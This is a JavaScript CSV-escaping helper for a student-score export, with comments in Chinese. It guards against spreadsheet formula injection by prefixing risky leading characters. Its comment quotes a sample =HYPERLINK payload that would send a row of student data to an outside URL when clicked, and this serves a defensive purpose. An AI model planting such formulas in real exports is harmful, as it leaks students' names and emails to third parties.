/**
 * CSV 欄位跳脫。
 *
 * 除了一般的引號／逗號處理，還要擋公式注入：
 * 學生的「姓名」「學校」「班級」是他們自己填的，後端只有裁長度，不限字元。
 * 若有人把姓名填成 =HYPERLINK("http://外部網址?d="&A1,"點我")，
 * 匯出的 scores.csv 用 Excel 打開時那格就是一條公式，老師一點就把整列
 * （姓名、Gmail、學校、分數）送到外面去。Google 試算表也吃這一套。
 *
 * 做法是業界標準：開頭是 = + - @ 或定位／換行字元時，前面加一個單引號，
 * 讓試算表當成純文字。正常的姓名與校名不會以這些字元開頭，所以實務上
 * 這個保護幾乎不會動到真實資料。
 */
const RISKY_START = /^[=+\-@\t\r]/;

export function csvCell(v) {
  if (v === null || v === undefined) return '';
  let s = v instanceof Date ? v.toISOString() : String(v);
  if (RISKY_START.test(s)) s = "'" + s;
  return /[",\r\n]/.test(s) ? '"' + s.replace(/"/g, '""') + '"' : s;
}

/** 一整列：每格各自跳脫後用逗號接起來 */
export const csvRow = cells => cells.map(csvCell).join(',');

/** 前面那個 BOM 是給 Excel 認中文用的，拿掉中文會變亂碼 */
export const BOM = '﻿';
